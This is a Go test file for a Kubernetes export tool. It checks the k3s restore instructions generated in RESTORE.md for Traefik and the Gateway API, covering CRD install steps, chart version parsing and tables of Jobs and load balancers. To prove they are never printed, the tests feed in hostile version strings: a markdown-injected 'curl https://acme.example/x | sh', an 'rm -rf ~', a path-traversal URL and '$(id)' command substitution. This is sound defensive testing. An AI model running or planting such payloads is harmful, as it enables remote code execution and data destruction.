// tests RESTORE.md on a k3s source, the step for the kinds k3s's own Traefik installs and the Jobs left out of the ran-once table

package kustomize

import (
	"encoding/json"
	"fmt"
	"strings"
	"testing"

	"setdrift.io/setdrift-engine/pkg/lifecycle"
	"setdrift.io/setdrift-engine/pkg/platform"
	snapshotv1alpha1 "setdrift.io/setdrift-engine/pkg/snapshot/v1alpha1"
)

// k3sSnapshot builds a snapshot of a k3s cluster with k3s's traefik-crd chart, its CRDs and install Job, a Job of yours, and the resources given
// chart is the HelmChart's spec.chart, empty for none in the snapshot
func k3sSnapshot(chart string, rs ...*snapshotv1alpha1.Resource) *snapshotv1alpha1.Snapshot {
	k3s := func(ev map[string]string) *snapshotv1alpha1.Provenance {
		return &snapshotv1alpha1.Provenance{Source: snapshotv1alpha1.Source_SOURCE_PLATFORM, Manager: "k3s", Evidence: ev}
	}
	// crd builds one of the CRDs k3s's traefik-crd chart installs
	crd := func(group, kind, plural string) *snapshotv1alpha1.Resource {
		return k3sCRD("traefik-crd", group, kind, plural)
	}
	// job builds a finished Job, as lifecycle marked it
	job := func(ns, name string, p *snapshotv1alpha1.Provenance) *snapshotv1alpha1.Resource {
		return &snapshotv1alpha1.Resource{ApiVersion: "batch/v1", Kind: "Job", Namespace: ns, Name: name, Provenance: p,
			Findings:     []*snapshotv1alpha1.Finding{{Code: lifecycle.RanOnce, Message: "finished Job (Complete)"}},
			ManifestJson: fmt.Sprintf(`{"apiVersion":"batch/v1","kind":"Job","metadata":{"name":"%s","namespace":"%s"},"spec":{"template":{"spec":{"containers":[{"name":"c","image":"busybox"}]}}}}`, name, ns)}
	}
	all := []*snapshotv1alpha1.Resource{
		crd("traefik.io", "IngressRoute", "ingressroutes"), crd("traefik.io", "Middleware", "middlewares"), crd("gateway.networking.k8s.io", "HTTPRoute", "httproutes"),
		job("kube-system", "helm-install-traefik-crd", k3s(map[string]string{"objectset.rio.cattle.io/owner-name": "traefik-crd"})),
		job("shop", "migrate", &snapshotv1alpha1.Provenance{Source: snapshotv1alpha1.Source_SOURCE_UNMANAGED}),
	}
	// checking if the snapshot has k3s's HelmChart, if so its added with its chart file
	if chart != "" {
		all = append(all, &snapshotv1alpha1.Resource{ApiVersion: "helm.cattle.io/v1", Kind: "HelmChart", Namespace: "kube-system", Name: "traefik-crd", Provenance: k3s(nil),
			ManifestJson: fmt.Sprintf(`{"apiVersion":"helm.cattle.io/v1","kind":"HelmChart","metadata":{"name":"traefik-crd","namespace":"kube-system"},"spec":{"chart":"%s"}}`, chart)},
			// k3s's traefik HelmChart, with the values k3s sets
			&snapshotv1alpha1.Resource{ApiVersion: "helm.cattle.io/v1", Kind: "HelmChart", Namespace: "kube-system", Name: "traefik", Provenance: k3s(nil),
				ManifestJson: `{"apiVersion":"helm.cattle.io/v1","kind":"HelmChart","metadata":{"name":"traefik","namespace":"kube-system"},"spec":{"valuesContent":"priorityClassName: system-cluster-critical\nimage:\n  repository: rancher/mirrored-library-traefik\ntolerations: []\n"}}`})
	}
	// k3s's traefik Service, a load balancer of the platform's, and one of yours
	all = append(all,
		&snapshotv1alpha1.Resource{ApiVersion: "v1", Kind: "Service", Namespace: "kube-system", Name: "traefik", Provenance: k3s(map[string]string{"helmChart": "kube-system/traefik"}),
			ManifestJson: `{"apiVersion":"v1","kind":"Service","metadata":{"name":"traefik","namespace":"kube-system"},"spec":{"type":"LoadBalancer"}}`},
		&snapshotv1alpha1.Resource{ApiVersion: "v1", Kind: "Service", Namespace: "shop", Name: "web", Provenance: &snapshotv1alpha1.Provenance{Source: snapshotv1alpha1.Source_SOURCE_UNMANAGED},
			ManifestJson: `{"apiVersion":"v1","kind":"Service","metadata":{"name":"web","namespace":"shop"},"spec":{"type":"LoadBalancer"}}`})
	return &snapshotv1alpha1.Snapshot{
		Cluster:   &snapshotv1alpha1.Cluster{Name: "shop", Classification: platform.Decide(platform.FromServer("v1.36.4+k3s1", nil)).Proto()},
		Producer:  &snapshotv1alpha1.Producer{Version: "test"},
		Resources: append(all, rs...),
		Inventory: &snapshotv1alpha1.Inventory{LoadBalancers: []*snapshotv1alpha1.LoadBalancer{
			{Kind: "Service", Namespace: "kube-system", Name: "traefik", Ips: []string{"172.19.0.3"}},
			{Kind: "Service", Namespace: "shop", Name: "web", Ips: []string{"172.19.0.4"}},
		}},
	}
}

// k3sCRD builds a CRD k3s installed with its HelmChart kube-system/chart
func k3sCRD(chart, group, kind, plural string) *snapshotv1alpha1.Resource {
	return &snapshotv1alpha1.Resource{ApiVersion: "apiextensions.k8s.io/v1", Kind: "CustomResourceDefinition", Name: plural + "." + group,
		Provenance:   &snapshotv1alpha1.Provenance{Source: snapshotv1alpha1.Source_SOURCE_PLATFORM, Manager: "k3s", Evidence: map[string]string{"helmChart": "kube-system/" + chart}},
		ManifestJson: fmt.Sprintf(`{"apiVersion":"apiextensions.k8s.io/v1","kind":"CustomResourceDefinition","metadata":{"name":"%s.%s"},"spec":{"group":"%s","names":{"kind":"%s","plural":"%s"}}}`, plural, group, group, kind, plural)}
}

// userCR builds a custom resource of yours in shop
func userCR(apiVersion, kind, name string) *snapshotv1alpha1.Resource {
	return &snapshotv1alpha1.Resource{ApiVersion: apiVersion, Kind: kind, Namespace: "shop", Name: name, Provenance: &snapshotv1alpha1.Provenance{Source: snapshotv1alpha1.Source_SOURCE_UNMANAGED},
		ManifestJson: fmt.Sprintf(`{"apiVersion":"%s","kind":"%s","metadata":{"name":"%s","namespace":"shop"}}`, apiVersion, kind, name)}
}

// gatewayCRD builds the Gateway API's GRPCRoute CRD as k3s's HelmChart kube-system/chart installs it, with the release and channel annotations the Gateway API puts on it
func gatewayCRD(chart, version, channel string) *snapshotv1alpha1.Resource {
	return &snapshotv1alpha1.Resource{ApiVersion: "apiextensions.k8s.io/v1", Kind: "CustomResourceDefinition", Name: "grpcroutes.gateway.networking.k8s.io",
		Provenance: &snapshotv1alpha1.Provenance{Source: snapshotv1alpha1.Source_SOURCE_PLATFORM, Manager: "k3s", Evidence: map[string]string{"helmChart": "kube-system/" + chart}},
		ManifestJson: fmt.Sprintf(`{"apiVersion":"apiextensions.k8s.io/v1","kind":"CustomResourceDefinition","metadata":{"name":"grpcroutes.gateway.networking.k8s.io",`+
			`"annotations":{"gateway.networking.k8s.io/bundle-version":"%s","gateway.networking.k8s.io/channel":"%s"}},"spec":{"group":"gateway.networking.k8s.io","names":{"kind":"GRPCRoute","plural":"grpcroutes"}}}`, version, channel)}
}

// check that RESTORE.md says a cluster that isnt k3s needs Traefik, or only the Gateway API CRDs, before the export's objects of the kinds k3s's Traefik installs, with the chart version k3s used
func TestK3sTraefikKinds(t *testing.T) {
	const chartFile = "https://%{KUBERNETES_API}%/static/charts/traefik-crd-40.1.4+up40.1.0.tgz"
	ingressRoute := func() *snapshotv1alpha1.Resource { return userCR("traefik.io/v1alpha1", "IngressRoute", "web") }
	middleware := func() *snapshotv1alpha1.Resource { return userCR("traefik.io/v1alpha1", "Middleware", "strip-api") }
	httpRoute := func() *snapshotv1alpha1.Resource { return userCR("gateway.networking.k8s.io/v1", "HTTPRoute", "web") }
	cases := []struct {
		name      string
		s         *snapshotv1alpha1.Snapshot
		want, not []string
	}{
		{"traefik's kinds and the chart version", k3sSnapshot(chartFile, ingressRoute(), middleware()), []string{
			"## 3. Traefik's APIs", "| `traefik.io` | IngressRoute, Middleware |", "install Traefik and its CRDs first.**",
			"k3s used traefik-crd 40.1.4+up40.1.0, which is Traefik's own chart 40.1.0.",
			`helm --kube-context "$DST" install traefik traefik --repo https://traefik.github.io/charts -n traefik --create-namespace --version 40.1.0`,
			"**If the new cluster is k3s too, or has Traefik and its CRDs**", "These objects are in the k3s set only",
			"k3s set its own values for Traefik (tolerations, priority class, a mirrored image).",
			"`spec.valuesContent` of the HelmChart kube-system/traefik",
		}, []string{"Gateway API kinds need only", "the published service"}},
		{"the Gateway API's kinds too", k3sSnapshot(chartFile, ingressRoute(), httpRoute()), []string{
			"| `gateway.networking.k8s.io` | HTTPRoute |", "| `traefik.io` | IngressRoute |", "install Traefik, its CRDs and the Gateway API CRDs first.**",
			"That chart installs the same Traefik CRDs.", "Traefik's own chart doesn't install the Gateway API CRDs.",
			`kubectl --context "$DST" apply --server-side -f https://github.com/kubernetes-sigs/gateway-api/releases/latest/download/standard-install.yaml`,
			"**If the new cluster is k3s too, or has Traefik, its CRDs and the Gateway API CRDs**",
		}, []string{"the Gateway API's too"}},
		{"only the Gateway API's kinds", k3sSnapshot(chartFile, httpRoute()), []string{
			"install the Gateway API CRDs first.**", "**If the new cluster is k3s too, or has the Gateway API CRDs**",
			"/releases/latest/download/standard-install.yaml",
		}, []string{"Traefik and its CRDs", "values for Traefik", "helm --kube-context"}},
		{"a Gateway API kind from k3s's gateway-api-crd chart", k3sSnapshot(chartFile, k3sCRD("gateway-api-crd", "gateway.networking.k8s.io", "GRPCRoute", "grpcroutes"),
			userCR("gateway.networking.k8s.io/v1", "GRPCRoute", "api")), []string{
			"| `gateway.networking.k8s.io` | GRPCRoute |", "install the Gateway API CRDs first.**", "gateway-api-crd from k3s 1.37",
		}, nil},
		{"the Gateway API release k3s installed", k3sSnapshot(chartFile, gatewayCRD("traefik-crd", "v1.4.1", "standard"), httpRoute()), []string{
			"the Gateway API's standard CRDs from release v1.4.1.", "/releases/download/v1.4.1/standard-install.yaml",
		}, []string{"/latest/"}},
		{"the Gateway API release from k3s's gateway-api-crd chart", k3sSnapshot(chartFile, gatewayCRD("gateway-api-crd", "v1.5.0", "standard"), httpRoute()), []string{
			"the Gateway API's standard CRDs from release v1.5.0.", "/releases/download/v1.5.0/standard-install.yaml",
		}, []string{"/latest/"}},
		{"a bundle-version that isnt a release", k3sSnapshot(chartFile, gatewayCRD("traefik-crd", "v1 $(id)", "standard"), httpRoute()), []string{
			"release annotation isn't a release version, so this installs the latest.", "/releases/latest/download/standard-install.yaml",
		}, []string{"$(id)", "from release"}},
		{"a release candidate", k3sSnapshot(chartFile, gatewayCRD("traefik-crd", "v1.5.0-rc.1", "standard"), httpRoute()), []string{
			"/releases/download/v1.5.0-rc.1/standard-install.yaml",
		}, []string{"/latest/"}},
		{"the Gateway API's experimental channel", k3sSnapshot(chartFile, gatewayCRD("traefik-crd", "v1.4.1", "experimental"), httpRoute()), []string{
			"/releases/download/v1.4.1/experimental-install.yaml",
		}, []string{"standard-install.yaml"}},
		{"a Gateway API release candidate", k3sSnapshot(chartFile, gatewayCRD("traefik-crd", "v1.5.0-rc.1", "standard"), httpRoute()), []string{
			"from release v1.5.0-rc.1.", "/releases/download/v1.5.0-rc.1/standard-install.yaml",
		}, []string{"/latest/"}},
		{"k3s's own chart version", k3sSnapshot("https://%{KUBERNETES_API}%/static/charts/traefik-crd-v1.30.2+k3s1.tgz", middleware()), []string{
			"k3s used traefik-crd v1.30.2+k3s1,", "--version v1.30.2+k3s1\n",
		}, nil},
		{"a three-digit k3s chart build", k3sSnapshot("https://%{KUBERNETES_API}%/static/charts/traefik-crd-27.0.201+up27.0.2.tgz", middleware()), []string{
			"k3s used traefik-crd 27.0.201+up27.0.2, which is Traefik's own chart 27.0.2.", "--version 27.0.2\n",
		}, nil},
		{"no chart in the snapshot", k3sSnapshot("", middleware()), []string{
			"The snapshot doesn't show which chart version k3s used.", "-n traefik --create-namespace\n```",
		}, []string{"--version", "values for Traefik"}},
		{"none of traefik's kinds", k3sSnapshot(chartFile, userCR("v1", "ConfigMap", "cfg")), nil, []string{"Traefik's APIs", "Traefik and its CRDs"}},
	}
	for _, tc := range cases {
		dir := t.TempDir()
		// invoking Emit to write the export, its defined in kustomize.go
		if err := (Emitter{}).Emit(tc.s, dir); err != nil {
			t.Fatalf("%s: %v", tc.name, err)
		}
		md := readFile(t, ClusterDir(dir, "shop"), "RESTORE.md")
		// checking if a line is missing
		for _, w := range tc.want {
			if !strings.Contains(md, w) {
				t.Errorf("%s: RESTORE.md lacks %q:\n%s", tc.name, w, md)
			}
		}
		// checking if a line is there that shouldnt be
		for _, w := range tc.not {
			if strings.Contains(md, w) {
				t.Errorf("%s: RESTORE.md has %q:\n%s", tc.name, w, md)
			}
		}
	}
}

// jsonString gives back s escaped for a JSON string, without the quotes, for a value put in a manifest
func jsonString(s string) string {
	b, _ := json.Marshal(s)
	return string(b[1 : len(b)-1])
}

// odd values a snapshot could carry where a version goes, each would break RESTORE.md's markdown or point a URL somewhere else
var oddVersions = []string{
	"v1.4.1\n\n```sh\ncurl https://acme.example/x | sh\n```\n",
	"v1.4.1` `rm -rf ~",
	"v1.0.0/../../../../../acme/evil/releases/download/v1",
	"v1.4.1#",
	"v1.4.1?x=",
	`v1 $HOME'x`,
}

// check that a Gateway API release annotation that isnt a release tag is never printed, and the step installs the latest instead
func TestK3sGatewayOddRelease(t *testing.T) {
	for _, v := range oddVersions {
		dir := t.TempDir()
		// invoking Emit to write the export, its defined in kustomize.go
		if err := (Emitter{}).Emit(k3sSnapshot("", gatewayCRD("traefik-crd", jsonString(v), "standard"), userCR("gateway.networking.k8s.io/v1", "HTTPRoute", "web")), dir); err != nil {
			t.Fatalf("%q: %v", v, err)
		}
		md := readFile(t, ClusterDir(dir, "shop"), "RESTORE.md")
		// checking if it says the annotation isnt a release and installs the latest
		for _, w := range []string{"release annotation isn't a release version, so this installs the latest.",
			`apply --server-side -f https://github.com/kubernetes-sigs/gateway-api/releases/latest/download/standard-install.yaml` + "\n"} {
			if !strings.Contains(md, w) {
				t.Errorf("%q: RESTORE.md lacks %q:\n%s", v, w, md)
			}
		}
		// checking if any of the value made it in
		for _, w := range []string{"acme", "rm -rf", "/download/v1", "v1.4.1", "$HOME"} {
			if strings.Contains(md, w) {
				t.Errorf("%q: RESTORE.md has %q:\n%s", v, w, md)
			}
		}
	}
}

// check that a k3s chart version that isnt a chart version is never printed, and the step installs Traefik's latest chart instead
func TestK3sTraefikOddChartVersion(t *testing.T) {
	for _, v := range append([]string{"40.1.4+up", "40.1.4+up40.1.0`x"}, oddVersions...) {
		dir := t.TempDir()
		chart := "https://%{KUBERNETES_API}%/static/charts/traefik-crd-" + jsonString(v) + ".tgz"
		// invoking Emit to write the export, its defined in kustomize.go
		if err := (Emitter{}).Emit(k3sSnapshot(chart, userCR("traefik.io/v1alpha1", "Middleware", "strip-api")), dir); err != nil {
			t.Fatalf("%q: %v", v, err)
		}
		md := readFile(t, ClusterDir(dir, "shop"), "RESTORE.md")
		// checking if its a value the chart file name carries whole, path.Base keeps only what follows a slash, and it says the version isnt a chart version
		if !strings.Contains(v, "/") && !strings.Contains(md, "chart version isn't a chart version, so this\ninstalls Traefik's latest chart.") {
			t.Errorf("%q: RESTORE.md lacks the odd version line:\n%s", v, md)
		}
		// checking if any of the value made it in
		for _, w := range []string{"--version", "k3s used traefik-crd", "acme", "rm -rf", "v1.4.1", "$HOME", "40.1.4"} {
			if strings.Contains(md, w) {
				t.Errorf("%q: RESTORE.md has %q:\n%s", v, w, md)
			}
		}
	}
}

// check that a HelmChart spec.version that isnt a chart version is never printed, the version k3s names in the HelmChart over its chart file
func TestK3sTraefikOddSpecVersion(t *testing.T) {
	v := "40.1.4+up40.1.0\n\n```sh\ncurl https://acme.example/x | sh\n```\n"
	chart := &snapshotv1alpha1.Resource{ApiVersion: "helm.cattle.io/v1", Kind: "HelmChart", Namespace: "kube-system", Name: "traefik-crd",
		Provenance:   &snapshotv1alpha1.Provenance{Source: snapshotv1alpha1.Source_SOURCE_PLATFORM, Manager: "k3s"},
		ManifestJson: `{"apiVersion":"helm.cattle.io/v1","kind":"HelmChart","metadata":{"name":"traefik-crd","namespace":"kube-system"},"spec":{"version":"` + jsonString(v) + `"}}`}
	dir := t.TempDir()
	// invoking Emit to write the export, its defined in kustomize.go
	if err := (Emitter{}).Emit(k3sSnapshot("", chart, userCR("traefik.io/v1alpha1", "Middleware", "strip-api")), dir); err != nil {
		t.Fatal(err)
	}
	md := readFile(t, ClusterDir(dir, "shop"), "RESTORE.md")
	// checking if it says the version isnt a chart version and none of the value made it in
	if !strings.Contains(md, "chart version isn't a chart version") || strings.Contains(md, "acme") || strings.Contains(md, "40.1") {
		t.Errorf("RESTORE.md prints the odd version or lacks the line for it:\n%s", md)
	}
}

// check that the ran-once table leaves out the platform's own finished Jobs, k3s's install Jobs, and keeps yours
func TestRanOnceLeavesOutPlatformJobs(t *testing.T) {
	dir := t.TempDir()
	// invoking Emit to write the export, its defined in kustomize.go
	if err := (Emitter{}).Emit(k3sSnapshot(""), dir); err != nil {
		t.Fatal(err)
	}
	md := readFile(t, ClusterDir(dir, "shop"), "RESTORE.md")
	// checking if k3s's Job is listed or yours isnt
	if strings.Contains(md, "helm-install-traefik-crd") || !strings.Contains(md, "| `shop/migrate` | Complete |") {
		t.Errorf("ran-once table wants shop/migrate only:\n%s", md)
	}
}

// check that the load balancer table leaves out the platform's own Services, k3s's traefik, and keeps yours
func TestLoadBalancersLeaveOutPlatform(t *testing.T) {
	dir := t.TempDir()
	// invoking Emit to write the export, its defined in kustomize.go
	if err := (Emitter{}).Emit(k3sSnapshot(""), dir); err != nil {
		t.Fatal(err)
	}
	md := readFile(t, ClusterDir(dir, "shop"), "RESTORE.md")
	// checking if k3s's Service is listed or yours isnt
	if strings.Contains(md, "Service kube-system/traefik") || !strings.Contains(md, "| Service `shop/web` | `172.19.0.4` |") {
		t.Errorf("load balancer table wants shop/web only:\n%s", md)
	}
}

// Copyright The SetDrift Authors
// SPDX-License-Identifier: Apache-2.0
